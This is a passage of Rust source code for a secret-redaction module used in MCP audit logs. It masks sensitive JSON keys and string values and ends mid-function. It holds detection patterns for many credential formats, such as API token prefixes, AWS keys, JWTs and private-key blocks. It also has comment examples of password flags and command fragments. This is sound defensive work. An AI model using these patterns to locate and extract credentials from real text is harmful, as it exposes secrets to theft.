//! Recursive JSON redaction for MCP audit / recording (spec 07).
//!
//! Keys whose name *is* or *ends with* (case-insensitive) one of the
//! sensitive suffixes are replaced with `"***"` at any object depth,
//! including array elements.
//!
//! String values are also scanned for a fixed list of credential
//! shapes, whatever key holds them (invariant 13: not configurable):
//! `sk-…`, `sk_live_…`, `sk_test_…`, `rk_live_…`, `ghp_…`, `gho_…`,
//! `ghu_…`, `ghs_…`, `ghr_…`, `github_pat_…`, `xoxa-`/`xoxb-`/`xoxp-…`,
//! `glpat-…`, `AIza…`, `npm_…`, the path of a Slack webhook
//! (`hooks.slack.com/services/…`), `AKIA` or `ASIA` + 16, a JWT
//! (`eyJ….….…`) anywhere in a text, PEM and PGP private-key blocks (any
//! `-----BEGIN …PRIVATE KEY…-----`), PuTTY key files, `Bearer …`,
//! `Basic …` (padded or not), Vauban tickets and keys (`vbw_…`, `vbn_…`),
//! every cookie of a `Cookie:` or `Set-Cookie:` header,
//! `NAME=value`, `NAME = value`, `name: value`, `name:value` and
//! `--name value` when the name is sensitive (`PGPASSWORD=…`,
//! `GITHUB_TOKEN=…`, YAML `password: …`, Azure `AccountKey=…;`), the
//! credential after any auth scheme (`Authorization: Token …`,
//! `Negotiate …`, `SSWS …`, `Digest …` with its parameters), a
//! `"key": value` pair of JSON quoted inside a text (`Response:
//! {"access_token":"…"}`, escaped quotes too) or of a Python literal
//! (`{'password': '…'}`), `<password>…</password>`, the password of
//! `-u user:password` / `--user` (curl, wget) and of `-p<password>` on a
//! MySQL or MariaDB client's command line, the password (or
//! token-as-user) of a URL, even when it holds `#`, `/` or `?`, and
//! sensitive URL query parameters. Only the matched span is replaced
//! with `***` (an assignment keeps its name); the rest of the text is
//! kept. Object keys are scanned like values: a key that is itself a
//! secret is replaced (made unique with `~2`, `~3`… when two collide).
//!
//! Key names are compared lowercased with `-`, `.` and spaces read as
//! `_`, and also split at their camelCase humps (`dataKey` reads as
//! `data_key`), so `api-key`, `X-Api-Key`, `api.key` and `api_key` are one key;
//! plurals (`passwords`, `secrets`, `tokens`…) count too; `pwd`, `pin`,
//! `otp`, `totp` and `seed` count only as whole words (`user_pin`, not
//! `spin`). Any `…_key` names key material (`signing_key`,
//! `encryption_key`, `master_key`, `hmac_key`, `session_key`) unless it
//! names a lookup, whole or after a `_` (`primary_key`, `sort_key`,
//! `ssh_public_key`, but not `escrow_key`); so do
//! `mnemonic`, `seed_phrase`, `signature` and `client_assertion`. A
//! `{"name": "Authorization", "value": …}` pair hides its value, whatever
//! the case of its field names (`Name`/`Value`, `Key`, `Header`, `Field`).
//! A number under a `…tokens` name is a token count (LLM usage) and stays.
//! In a list, the item after a lone option of a sensitive name goes
//! (`["--password", "hunter2"]`, `["-u", "user:password"]`), and so does a
//! PEM text in base64 (`LS0tLS1CRUdJTi…`), a certificate included.
//!
//! A string that is itself a JSON text is read member by member, a key
//! given twice included, and only the masked spans of it are rewritten:
//! numbers, key order, spacing and escapes elsewhere keep their bytes.
//!
//! A text that starts like JSON (after blanks or a BOM) but that the
//! parser refuses (`NaN`, `1e400`, a trailing comma, a raw control
//! character, a lone surrogate) is read loosely: every quoted key, of any
//! characters and with its escapes decoded, hides its value when it is
//! sensitive, up to the end of the text when the value never closes.
//!
//! The agent writes the text the masks are found in, so a mask ends where
//! the secret ends: a separator, a line break or a `$(…)` ends a value of
//! free text, and a private key ends with its last base64 line. A header
//! line of a key that holds an odd character stays readable, and the key
//! after it goes all the same. What an
//! approver reads also says how much is masked (`mcp_args_view`). A word
//! after an escape written out (`\\n`, `\\r`, `\\t`) starts like any other.
//!
//! Fail closed: a value nested deeper than [`MAX_DEPTH`], or a text that
//! is JSON nested deeper than the parser reads, is replaced whole.
//!
//! Work is linear in the input for every rule: a candidate that fails
//! marks the run it read as dead, so no later start inside that run reads
//! it again (`"eyJ-".repeat(n)` once took quadratic time).

use serde_json::{Map, Value};
use std::collections::HashMap;

const SENSITIVE_SUFFIXES: &[&str] = &[
    "password",
    "passwd",
    "passphrase",
    "secret",
    "token",
    "api_key",
    "apikey",
    "authorization",
    "bearer",
    "cookie",
    "private_key",
    "client_secret",
    "credential",
    "access_token",
    "refresh_token",
    "credentials",
    "privatekey",
    "secret_key",
    "secretkey",
    "secret_access_key",
    "secretaccesskey",
    // Plurals: a list of secrets is secret too.
    "passwords",
    "passwds",
    "passphrases",
    "secrets",
    "tokens",
    "api_keys",
    "apikeys",
    "cookies",
    "private_keys",
    "privatekeys",
    "secret_keys",
    "secretkeys",
    // Names that hold a secret under another word.
    "secretstring",
    "secret_string",
    "secretvalue",
    "secret_value",
    "passcode",
    "passcodes",
    "ssh_key",
    "sshkey",
    "ssh_keys",
    "private_key_pem",
    "privatekeypem",
    "password_confirmation",
    "passwordconfirmation",
    "auth_key",
    "authkey",
    // A web session cookie (`sessionid`, `JSESSIONID`). `session_id` is
    // not one: it keys Vauban's own audit and recording events.
    "sessionid",
    // Azure storage and service bus connection strings.
    "accountkey",
    "account_key",
    "sharedaccesskey",
    "shared_access_key",
    // Key material by its use (the `_key` rule below catches the
    // spelled-out forms; these are the joined camelCase ones).
    "signingkey",
    "encryptionkey",
    "masterkey",
    "hmackey",
    "sessionkey",
    "privkey",
    "priv_key",
    "licensekey",
    // A kubeconfig (`client-key-data`), the pull secret of a cluster, and
    // the hash of a password (tried offline).
    "key_data",
    "keydata",
    "dockerconfigjson",
    "dockercfg",
    "password_hash",
    "passwordhash",
    // Wallet seeds and recovery phrases.
    "seed_phrase",
    "seedphrase",
    "mnemonic",
    "mnemonics",
    // A signature proves the key; an assertion is a signed credential.
    "signature",
    "signatures",
    "client_assertion",
    "clientassertion",
    "saml_assertion",
    "samlassertion",
];

/// Names ending in `_key` (or `_keys`) that name a lookup, not key
/// material: every other `…_key` is masked (`signing_key`, `data_key`,
/// `license_key`, `escrow_key`). A name is kept when it is one of these
/// whole or ends in `_` and one of these (`ssh_public_key`, not
/// `escrow_key`). `message_key` and `group_key` are left out: both name a
/// key in end-to-end messaging.
const NON_SECRET_KEYS: &[&str] = &[
    "primary_key",
    "foreign_key",
    "sort_key",
    "partition_key",
    "hash_key",
    "range_key",
    "row_key",
    "shard_key",
    "cache_key",
    "idempotency_key",
    "dedup_key",
    "deduplication_key",
    "routing_key",
    "lookup_key",
    "index_key",
    "unique_key",
    "composite_key",
    "natural_key",
    "surrogate_key",
    "map_key",
    "object_key",
    "issue_key",
    "project_key",
    "translation_key",
    "i18n_key",
    "public_key",
];

/// Short names that only count whole (`pwd`, not `cwd`; `pin`, not
/// `spin`; `otp`, not `otp_enabled`).
const SENSITIVE_WHOLE: &[&str] = &["pwd", "pass", "pin", "otp", "totp", "seed"];

/// Extra names that hide a URL query value (`?key=…`, `&sig=…`).
const SENSITIVE_QUERY: &[&str] = &["key", "sig", "code"];

/// Fields that name the secret in a `{"name": …, "value": …}` pair.
const PAIR_NAME_FIELDS: &[&str] = &["name", "key", "header", "field"];

/// Short keys that must match exactly (or `_auth` / `-auth`) so
/// `author` is not treated as sensitive.
const SENSITIVE_EXACT: &[&str] = &["auth"];

const REDACTED: &str = "***";

/// Deepest nesting walked, values and JSON texts inside strings together.
/// Anything deeper is replaced whole.
pub const MAX_DEPTH: usize = 128;

/// Longest window searched past a URL's authority for the `@` that ends
/// a password holding `/`, `?` or `#`.
const MAX_WIDE_USERINFO: usize = 512;

/// Longest label of a `-----BEGIN …-----` line.
const MAX_PEM_LABEL: usize = 64;

/// Longest key of a `"key": value` pair read inside a text.
const MAX_TEXT_KEY: usize = 128;

#[cfg(test)]
thread_local! {
    /// Bytes read by the scanners, for the linear-work tests.
    static WORK: std::cell::Cell<u64> = const { std::cell::Cell::new(0) };
}

/// More than any text of these tests costs.
#[cfg(test)]
const MAX_WORK: u64 = 1 << 28;

/// Count `n` bytes read (tests only).
#[inline]
fn charge(n: usize) {
    #[cfg(test)]
    WORK.with(|w| {
        w.set(w.get().saturating_add(n as u64 + 1));
        // A reading that never ends fails its test, instead of hanging it.
        assert!(w.get() < MAX_WORK, "a text is read without end");
    });
    #[cfg(not(test))]
    let _ = n;
}

/// Return a deep-cloned Value with sensitive fields redacted.
#[must_use]
pub fn redact_sensitive_json(value: &Value) -> Value {
    #[cfg(test)]
    WORK.with(|w| w.set(0));
    redact_value(value, 0)
}

/// Characters that separate or start commands in a shell or a script. A
/// backslash is one: `\u003b`, `\x3b` or `\073` is a `;` for whoever reads it.
const COMMAND_CHARS: &[char] = &[
    ' ', '\t', '\n', '\r', ';', '|', '&', '$', '`', '(', '<', '>', '\\',
];

thread_local! {
    /// A mask written since [`redact_and_look`] began hides a command
    /// character. Every place that writes a mask says what it hides
    /// ([`hide`]): what a text holds before and after cannot tell, since the
    /// agent writes what is around the mask, and some of it is encoded again.
    static HIDES_COMMAND: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
    /// A mask stands inside a text, or after an option of a list: whatever
    /// rule put it there, the agent chose what is around it, and it may hide a
    /// word of a command (`rm sk-…`, `-v secrets:/etc`).
    static HIDES_WORD: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// What the masks of a value hide.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Hidden {
    /// A space, a line break or a command character.
    pub command: bool,
    /// What may be a word of a command: it is inside a text, or follows an
    /// option.
    pub word: bool,
}

/// A mask is written over `text`.
fn hide(text: &str) {
    charge(text.len());
    if text.contains(COMMAND_CHARS) {
        HIDES_COMMAND.set(true);
    }
}

/// A mask is written over `value`: its texts and its keys.
fn hide_value(value: &Value) {
    match value {
        Value::String(s) => hide(s),
        Value::Array(items) => items.iter().for_each(hide_value),
        Value::Object(members) => members.iter().for_each(|(k, v)| {
            hide(k);
            hide_value(v);
        }),
        _ => {}
    }
}

/// [`redact_sensitive_json`], and what the masks hide.
pub fn redact_and_look(value: &Value) -> (Value, Hidden) {
    HIDES_COMMAND.set(false);
    HIDES_WORD.set(false);
    let masked = redact_sensitive_json(value);
    let hidden = Hidden {
        command: HIDES_COMMAND.get(),
        word: HIDES_WORD.get(),
    };
    (masked, hidden)
}

fn redact_value(value: &Value, depth: usize) -> Value {
    if depth > MAX_DEPTH {
        hide_value(value);
        return Value::String(REDACTED.to_string());
    }
    match value {
        Value::Object(map) => Value::Object(redact_object(map, depth)),
        Value::Array(arr) => redact_list(arr, depth, false),
        Value::String(s) => Value::String(redact_text(s, depth)),
        other => other.clone(),
    }
}

/// A list of arguments; `client` when what is beside it runs a database client.
fn redact_list(arr: &[Value], depth: usize, mut client: bool) -> Value {
    let mut before: Option<&Value> = None;
    let mut out = Vec::with_capacity(arr.len());
    for v in arr {
        let password = v.as_str().filter(|_| client).and_then(client_password);
        client |= v.as_str().is_some_and(is_client);
        let flag = before.replace(v).and_then(Value::as_str);
        let hidden = flag.is_some_and(|f| flag_hides(f, v.as_str(), v.is_number()));
        out.push(if hidden {
            hide_value(v);
            Value::String(REDACTED.to_string())
        } else if let Some(password) = password {
            Value::String(password)
        } else {
            redact_value(v, depth + 1)
        });
    }
    Value::Array(out)
}

/// `value` is a database client, or a list that starts one.
fn runs_client(value: &Value) -> bool {
    match value {
        Value::String(s) => is_client(s),
        Value::Array(items) => items.iter().any(|v| v.as_str().is_some_and(is_client)),
        _ => false,
    }
}

/// The options of a database client given as one text (`-u root -p…`), read as
/// on its command line. `None` for any other text.
fn client_options(text: &str, depth: usize) -> Option<String> {
    const CLIENT: &str = "mysql ";
    if !text.trim_start().starts_with('-') {
        return None;
    }
    let masked = redact_text(&format!("{CLIENT}{text}"), depth);
    masked.strip_prefix(CLIENT).map(str::to_string)
}

fn redact_object(map: &Map<String, Value>, depth: usize) -> Map<String, Value> {
    // `{"command": "mysql", "args": ["-p…"]}`: the program and its options.
    let client = map.values().any(runs_client);
    // `{"name": "Authorization", "value": "Bearer …"}`: the value is the
    // secret the name names.
    let pair_secret = map.iter().any(|(k, v)| {
        PAIR_NAME_FIELDS.contains(&normalize_key(k).as_str())
            && v.as_str().is_some_and(key_is_sensitive)
    });
    let mut out = Map::new();
    let mut next_suffix: HashMap<String, usize> = HashMap::new();
    for (k, v) in map {
        let value = if masks(k, v) || (pair_secret && k.eq_ignore_ascii_case("value")) {
            hide_value(v);
            Value::String(REDACTED.to_string())
        } else {
            match v {
                Value::Array(items) if client && depth < MAX_DEPTH => {
                    redact_list(items, depth + 1, true)
                }
                Value::String(s) if client && let Some(s) = client_options(s, depth + 1) => {
                    Value::String(s)
                }
                _ => redact_value(v, depth + 1),
            }
        };
        // A key can be a secret too (`{"ghp_…": 1}`).
        let key = redact_text(k, depth + 1);
        let key = if key == *k {
            key
        } else {
            unique_key(
                key,
                |c| map.contains_key(c) || out.contains_key(c),
                &mut next_suffix,
            )
        };
        out.insert(key, value);
    }
    out
}

/// `base`, or `base~2`, `base~3`…: a name neither the input nor the
/// output holds, so a masked key never overwrites another.
fn unique_key(
    base: String,
    taken: impl Fn(&str) -> bool,
    next: &mut HashMap<String, usize>,
) -> String {
    if !taken(&base) {
        return base;
    }
    let n = next.entry(base.clone()).or_insert(2);
    loop {
        let candidate = format!("{base}~{n}");
        *n += 1;
        if !taken(&candidate) {
            return candidate;
        }
    }
}

/// In a list of arguments (`["login", "--password", "hunter2"]`), the item
/// `flag` hides the one after it, a text or a number: a lone option whose
/// name is sensitive, or `-u` before a `user:password`.
fn flag_hides(flag: &str, next: Option<&str>, next_is_number: bool) -> bool {
    let hides = flag_names_secret(flag, next, next_is_number);
    if hides {
        HIDES_WORD.set(true);
    }
    hides
}

fn flag_names_secret(flag: &str, next: Option<&str>, next_is_number: bool) -> bool {
    if next.is_none() && !next_is_number {
        return false;
    }
    if !flag.is_empty() && user_flag_len(flag) == flag.len() {
        return next
            .and_then(|n| n.split_once(':'))
            .is_some_and(|(_, p)| !is_remote_path(flag, p.as_bytes()));
    }
    let Some(name) = flag.strip_prefix('-') else {
        return false;
    };
    let name = name.strip_prefix('-').unwrap_or(name);
    if takes_no_value(name) {
        return false;
    }
    let digits = |n: &str| !n.is_empty() && n.bytes().all(|c| c.is_ascii_digit());
    name.len() <= MAX_TEXT_KEY
        && name.bytes().all(is_name_byte)
        && masks_by(name, next_is_number || next.is_some_and(digits))
}

/// `no-password`, `no-ask-password`: an option that switches something off
/// takes no value. What follows it is a command, and the approver reads it.
fn takes_no_value(option: &str) -> bool {
    option
        .get(..3)
        .is_some_and(|p| p.eq_ignore_ascii_case("no-") || p.eq_ignore_ascii_case("no_"))
}

/// `key` hides `value`. A number under a `…tokens` name is a count
/// (`max_tokens`, `input_tokens`), not a secret.
fn masks(key: &str, value: &Value) -> bool {
    masks_by(key, value.is_number())
}

fn masks_by(key: &str, is_number: bool) -> bool {
    key_is_sensitive(key) && !(is_count_name(key) && is_number)
}

fn is_count_name(name: &str) -> bool {
    normalize_key(name).ends_with("tokens")
}

/// Lowercase, `-`, `.` and spaces read as `_`.
fn normalize_key(key: &str) -> String {
    charge(key.len());
    key.trim()
        .chars()
        .map(|c| match c {
            '-' | ' ' | '.' => '_',
            c => c.to_ascii_lowercase(),
        })
        .collect()
}

/// `dataKey` → `data_Key`: a `_` between a lowercase letter or digit
/// and the uppercase letter that follows it.
fn split_camel(key: &str) -> String {
    let mut out = String::with_capacity(key.len() + 4);
    let mut prev_lower = false;
    for c in key.chars() {
        if c.is_ascii_uppercase() && prev_lower {
            out.push('_');
        }
        prev_lower = c.is_ascii_lowercase() || c.is_ascii_digit();
        out.push(c);
    }
    out
}

/// The name as written (`apikey`), and split at its camelCase humps
/// (`dataKey` → `data_key`): either one being sensitive is enough.
/// So is the name before a number (`password1`, `API_TOKEN_2`).
fn key_is_sensitive(key: &str) -> bool {
    let unnumbered = key.trim_end_matches(|c: char| c.is_ascii_digit());
    let key = if unnumbered.len() < key.len() {
        unnumbered.trim_end_matches(['_', '-', '.'])
    } else {
        key
    };
    name_is_sensitive(&normalize_key(key)) || {
        let split = split_camel(key);
        split.len() != key.len() && name_is_sensitive(&normalize_key(&split))
    }
}

fn name_is_sensitive(k: &str) -> bool {
    if SENSITIVE_EXACT.contains(&k) || k.ends_with("_auth") {
        return true;
    }
    if SENSITIVE_WHOLE
        .iter()
        .any(|w| k == *w || k.strip_suffix(w).is_some_and(|h| h.ends_with('_')))
    {
        return true;
    }
    SENSITIVE_SUFFIXES.iter().any(|suf| k.ends_with(suf)) || is_key_material(k)
}

/// `…_key` / `…_keys` that is not a lookup name ([`NON_SECRET_KEYS`]).
fn is_key_material(k: &str) -> bool {
    let name = k.strip_suffix('s').unwrap_or(k);
    name.ends_with("_key")
        && name.len() > "_key".len()
        && !NON_SECRET_KEYS
            .iter()
            .any(|n| name == *n || name.strip_suffix(n).is_some_and(|h| h.ends_with('_')))
}

fn query_name_is_sensitive(name: &str) -> bool {
    key_is_sensitive(name) || SENSITIVE_QUERY.contains(&normalize_key(name).as_str())
}

/// serde_json's refusal of a text nested past its recursion limit.
fn is_too_deep(e: &serde_json::Error) -> bool {
    e.to_string().starts_with("recursion limit exceeded")
}

/// The mask of a text that cannot be read.
fn all_hidden(s: &str) -> String {
    hide(s);
    REDACTED.to_string()
}

fn redact_text(s: &str, depth: usize) -> String {
    // A text that is itself a JSON document (a tool that answers with
    // its data serialised in `content[].text`) is masked by key too.
    // Untouched documents keep their exact bytes.
    let t = s.trim_start_matches(|c: char| c.is_whitespace() || c == '\u{feff}');
    let mut broken = false;
    if t.starts_with(['{', '[']) {
        charge(s.len());
        match serde_json::from_str::<Value>(s) {
            // Each value of the text is read where it stands, a key given
            // twice included, and only the masked spans are rewritten:
            // numbers, order, spacing and escapes elsewhere stay as sent.
            Ok(_) => return redact_json_text(s, depth + 1).unwrap_or_else(|| all_hidden(s)),
            // Too deep to read: never kept unread.
            Err(e) if is_too_deep(&e) => return all_hidden(s),
            // Refused (`NaN`, `1e400`, a trailing comma, a raw control
            // character, a BOM, a lone surrogate): read loosely, so a key
            // of any characters still hides its value.
            Err(_) => broken = true,
        }
    }
    let loose = broken.then(|| redact_loose_json(s, depth + 1));
    // `[ -f x ] && …` is read loosely too: a word it hides is one of a text.
    if loose.as_deref().is_some_and(|l| l != s) {
        HIDES_WORD.set(true);
    }
    redact_free_text(loose.as_deref().unwrap_or(s))
}

/// Levels of JSON in JSON read in a text that is no JSON document.
const MAX_ESCAPE_LEVELS: usize = 3;

/// The secrets of a text that is no JSON document. It is read as it was sent,
/// then with the escapes of one more level read each time ([`unescaped`]):
/// what any reading hides is masked, and what none hides keeps its bytes.
fn redact_free_text(s: &str) -> String {
    let mut spans = secret_spans(s);
    let mut levels: Vec<Vec<Written>> = Vec::new();
    let mut read = std::borrow::Cow::Borrowed(s);
    while levels.len() < MAX_ESCAPE_LEVELS
        && let Some((text, written)) = unescaped(&read)
    {
        levels.push(written);
        spans.extend(secret_spans(&text).into_iter().map(|span| {
            let back = |span, level: &Vec<Written>| sent(level, span);
            levels.iter().rev().fold(span, back)
        }));
        read = text.into();
    }
    if !levels.is_empty() {
        spans = joined(spans, true);
    }
    let masked = masked_at(s, &spans).0;
    HIDES_WORD.set(HIDES_WORD.get() || masked != s);
    masked
}

/// The bytes of the secrets of `s`, in order and apart: each rule reads the
/// text the one before it masked.
fn secret_spans(s: &str) -> Vec<(usize, usize)> {
    let mut spans = shape_spans(s);
    for rule in [userinfo_spans, query_spans, crate::redact_pairs::pair_spans] {
        let (text, masks) = masked_at(s, &spans);
        let more = rule(&text);
        spans.extend(more.iter().map(|&span| sent(&masks, span)));
        spans = joined(spans, false);
    }
    spans
}

/// `spans` in order, those that overlap made one; also those that only touch
/// when `touching`.
fn joined(mut spans: Vec<(usize, usize)>, touching: bool) -> Vec<(usize, usize)> {
    spans.sort_unstable();
    let mut out: Vec<(usize, usize)> = Vec::with_capacity(spans.len());
    for (from, to) in spans {
        match out.last_mut() {
            Some(last) if from < last.1 || touching && from == last.1 => last.1 = last.1.max(to),
            _ => out.push((from, to)),
        }
    }
    out
}

/// The bytes of `span`, found in a text rewritten at `written`, in the text it
/// was made from: a place inside a rewritten part is its start or its end.
fn sent(written: &[Written], (from, to): (usize, usize)) -> (usize, usize) {
    let place = |at: usize, end: bool| {
        let k = written.partition_point(|w| w.plain.1 <= at);
        match (
            written.get(k),
            k.checked_sub(1).and_then(|k| written.get(k)),
        ) {
            (Some(w), _) if w.plain.0 < at => {
                if end {
                    w.sent.1
                } else {
                    w.sent.0
                }
            }
            (_, Some(w)) => w.sent.1 + (at - w.plain.1),
            _ => at,
        }
    };
    (place(from, false), place(to, true))
}

/// A part of a text that was rewritten (an escape read, a secret masked): its
/// bytes in the new text and in the text as it was sent.
struct Written {
    plain: (usize, usize),
    sent: (usize, usize),
}

/// `s` with the escapes a JSON string may hold read, one level of them, so
/// that a text cut out of a JSON document is read as the text it says: a key or
/// a password otherwise stops at the first `\/`, `\u002B` or `\"`. `None` when
/// it holds none.
fn unescaped(s: &str) -> Option<(String, Vec<Written>)> {
    charge(s.len());
    let mut out = String::new();
    let mut all = Vec::new();
    let mut copied = 0;
    let mut i = 0;
    while let Some(at) = s[i..].find('\\').map(|n| i + n) {
        let mut rest = s[at + 1..].chars();
        let c = match rest.next() {
            Some(c @ ('"' | '\\' | '/')) => Some(c),
            Some('n') => Some('\n'),
            Some('r') => Some('\r'),
            Some('t') => Some('\t'),
            Some('u') => hex4(rest.as_str()).map(|unit| {
                rest.nth(3);
                decode_unit(unit, &mut rest)
            }),
            _ => None,
        };
        let Some(c) = c else {
            i = at + 1;
            continue;
        };
        i = s.len() - rest.as_str().len();
        out.push_str(&s[copied..at]);
        let from = out.len();
        out.push(c);
        copied = i;
        all.push(Written {
            plain: (from, out.len()),
            sent: (at, i),
        });
    }
    if all.is_empty() {
        return None;
    }
    out.push_str(&s[copied..]);
    Some((out, all))
}

/// A text that starts like JSON but that the parser refused, read
/// loosely: every quoted key followed by `:` is decoded (escapes and
/// surrogate pairs included) and, when sensitive, its value is masked: a
/// string keeps its quotes, any other value (a number, `NaN`, an object
/// or array up to its matching close) becomes `***`. A value never closed
/// is masked to the end. A key may be single-quoted (`{'db/password':
/// …}`), and comments (`/* … */`, `// …`) may stand before the value. A
/// `{"name": "X-Api-Key", "value": …}` pair hides its value, the name
/// before or after it. A string value that holds quotes is a text of its
/// own and is redacted as one. JSON quoted with `\"` inside the text is
/// read the same way, its own quoted texts included.
fn redact_loose_json(s: &str, depth: usize) -> String {
    let once = loose_pass(s, depth, false);
    if once.contains("\\\"") || once.contains("\\u0022") {
        loose_pass(&once, depth, true)
    } else {
        once
    }
}

/// JSON texts inside strings of a broken text that the loose reader
/// follows, one inside the other; the next one is masked whole. Each
/// level is read again, so the bound keeps the work linear.
const MAX_LOOSE_NESTING: usize = 3;

/// The depth one nested text costs, so that [`MAX_LOOSE_NESTING`] of
/// them stay within [`MAX_DEPTH`] and the next goes past it.
const LOOSE_STEP: usize = MAX_DEPTH / (MAX_LOOSE_NESTING + 1) + 1;

/// Keys read before one value when comments stand between them; past it the
/// text is a trap (`"a":/*"a":/*… */1` makes each key read the same comment
/// and value again) and the value is masked with what precedes it.
const MAX_KEYS_PER_VALUE: usize = 4;

/// An open `{` or `[` of a loose reading.
const FRAME_OBJECT: u8 = 1;
/// The object holds a name field naming a secret (`"name": "X-Api-Key"`).
const FRAME_NAMED_SECRET: u8 = 2;
/// The block is the value of a `value` key: it ends that value's span.
const FRAME_VALUE_BLOCK: u8 = 4;

/// A rewrite of `s[start..end]`: a mask wins over a nested text's
/// rewrite of the same bytes.
type LooseEdit = (usize, usize, u8, String);
const EDIT_MASK: u8 = 0;
const EDIT_TEXT: u8 = 1;

/// The `value` of an object waiting for the object's end: whether a
/// name field names a secret is known then. `(object depth, start, end,
/// quote)`; `end` is `usize::MAX` while the block it opens is read.
type PendingValue = (usize, usize, usize, Option<u8>);

/// One loose reading of `s`. With `escaped`, its escapes are read first
/// ([`unescaped`]): JSON quoted inside a JSON string.
fn loose_pass(s: &str, depth: usize, escaped: bool) -> String {
    charge(s.len());
    // The text read, and which of its parts were written otherwise.
    let (view, written): (std::borrow::Cow<'_, str>, Vec<Written>) = match unescaped(s) {
        Some((view, written)) if escaped => (view.into(), written),
        _ => (s.into(), Vec::new()),
    };
    let raw = |i: usize| match written.partition_point(|w| w.plain.1 <= i) {
        0 => i,
        k => written[k - 1].sent.1 + (i - written[k - 1].plain.1),
    };
    // The quotes of a string stay as they were written.
    let as_sent = |i: usize| &s[raw(i)..raw(i + 1)];
    let mask_of = |start: usize, quote: Option<u8>| match quote {
        Some(_) => format!("{0}{REDACTED}{0}", as_sent(start)),
        None => REDACTED.to_string(),
    };
    let v = view.as_bytes();
    let mut edits: Vec<LooseEdit> = Vec::new();
    let mut frames: Vec<u8> = Vec::new();
    let mut pending: Vec<PendingValue> = Vec::new();
    // A `'` never closed: no later one opens a key.
    let mut single_open = true;
    let mut comments = Comments::default();
    // Keys whose comments ended at one place, by that place.
    let mut commented: HashMap<usize, usize> = HashMap::new();
    // By open block, the depth of the object its pairs belong to: its own,
    // or that of the block around it when it was left open by a cut
    // ([`json_block`]), since what closes it may as well close that one.
    let mut owners: Vec<usize> = Vec::new();
    // A single-quoted value after a comment: where, and past its end.
    let mut quoted_value: Option<(usize, usize)> = None;
    // Up to there a comment stands before a value: its brackets are no blocks.
    let mut comment_end = 0;
    // The end of the last bare `value` read.
    let mut bare = 0;
    let mut i = 0;
    while i < v.len() {
        // Passed whole, as without a comment: quotes and brackets inside it
        // are its own.
        if let Some((_, past)) = quoted_value.take_if(|(at, _)| i >= *at) {
            i = i.max(past);
            continue;
        }
        match v[i] {
            b'{' | b'[' | b'}' | b']' if i < comment_end => {
                i += 1;
                continue;
            }
            b'{' | b'[' => {
                let mut frame = if v[i] == b'{' { FRAME_OBJECT } else { 0 };
                if pending
                    .last()
                    .is_some_and(|p| p.1 == i && p.2 == usize::MAX)
                {
                    frame |= FRAME_VALUE_BLOCK;
                }
                frames.push(frame);
                owners.push(frames.len());
                i += 1;
                continue;
            }
            b'}' | b']' => {
                close_frame(&mut frames, &mut pending, i + 1, |s, e, q| {
                    edits.push((raw(s), raw(e.min(v.len())), EDIT_MASK, mask_of(s, q)));
                });
                owners.truncate(frames.len());
                i += 1;
                continue;
            }
            b'"' => {}
            b'\'' if single_open && at_key_position(v, i) => {}
            _ => {
                i += 1;
                continue;
            }
        }
        let quote = v[i];
        let Some(close) = loose_string_close(v, i + 1, quote) else {
            if quote == b'"' {
                break;
            }
            single_open = false;
            i += 1;
            continue;
        };
        let body = &view[i + 1..close];
        let mut j = close + 1;
        j += run_len(&v[j..], |c| c.is_ascii_whitespace());
        // A comment may stand between a key and its colon too.
        if v.get(j) == Some(&b'/')
            && let Some(at) = comments.skip(v, j)
            && v.get(at) == Some(&b':')
        {
            // Nothing reads it below: what it quotes may be a secret.
            if v[j..at].iter().any(|c| matches!(c, b'"' | b'\'')) {
                edits.push((raw(j), raw(at), EDIT_MASK, REDACTED.to_string()));
            }
            j = at;
        }
        if v.get(j) != Some(&b':') {
            if quote == b'"' {
                // A value that holds quotes may be a JSON text of its own.
                // Its quotes may all be written as their code.
                let coded = !body.contains("\\\"") && body.contains("\\u0022");
                if coded || body.contains("\\\"") {
                    let text = decode_loose(body);
                    let nested = depth + LOOSE_STEP;
                    let mut masked = if nested > MAX_DEPTH {
                        REDACTED.to_string()
                    } else {
                        redact_text(&text, nested)
                    };
                    // Written again, it must read as it was sent: a `\x3b`
                    // is no `x3b`, and a `\u0023` no `#`.
                    let same = || {
                        reads_the_same(body, coded)
                            && (!escaped || reads_the_same(&s[raw(i + 1)..raw(close)], false))
                    };
                    if masked != text && (nested > MAX_DEPTH || !same()) {
                        hide(body);
                        masked = REDACTED.to_string();
                    }
                    if masked != text {
                        let quoted =
                            serde_json::to_string(&masked).unwrap_or_else(|_| masked_json());
                        let mut inner = quoted[1..quoted.len() - 1].to_string();
                        if coded {
                            inner = inner.replace("\\\"", "\\u0022");
                        }
                        if escaped {
                            inner = inner.replace('\\', "\\\\");
                        }
                        // A quote reads the same with a backslash or without
                        // one: written as the one that opens the string.
                        if as_sent(i) != "\"" {
                            inner = inner.replace('"', "\\\"");
                        }
                        let quoted = format!("{}{inner}{}", as_sent(i), as_sent(close));
                        edits.push((raw(i), raw(close + 1), EDIT_TEXT, quoted));
                    }
                }
                i = close + 1;
                // `"--password", "hunter2"` in a list, not in an object.
                if frames.last().is_some_and(|f| f & FRAME_OBJECT == 0)
                    && body.starts_with('-')
                    && v.get(j) == Some(&b',')
                {
                    let next = j + 1 + run_len(&v[j + 1..], |c| c.is_ascii_whitespace());
                    let flag = decode_loose(body);
                    if v.get(next) == Some(&b'"') {
                        let end = loose_string_close(v, next + 1, b'"').unwrap_or(v.len());
                        if flag_hides(&flag, view.get(next + 1..end), false) {
                            edits.push((raw(next + 1), raw(end), EDIT_MASK, REDACTED.to_string()));
                            i = (end + 1).min(v.len());
                        }
                    } else if v.get(next).is_some_and(u8::is_ascii_digit)
                        && flag_hides(&flag, None, true)
                    {
                        let end = next + loose_scalar_len(v, next);
                        edits.push((raw(next), raw(end), EDIT_MASK, REDACTED.to_string()));
                        i = end;
                    }
                }
            } else {
                // An apostrophe of prose: the text after it is read on.
                i += 1;
            }
            continue;
        }
        j += 1;
        j += run_len(&v[j..], |c| c.is_ascii_whitespace());
        let key = decode_loose(body);
        let sensitive = key_is_sensitive(&key);
        let is_value = key.eq_ignore_ascii_case("value");
        let is_name = PAIR_NAME_FIELDS.contains(&normalize_key(&key).as_str());
        if sensitive || is_value || is_name {
            // Comments before the value hide nothing; one never closed
            // runs to the end: nothing after it is read.
            let Some(at) = comments.skip(v, j) else {
                if sensitive || is_value {
                    edits.push((raw(j), raw(v.len()), EDIT_MASK, REDACTED.to_string()));
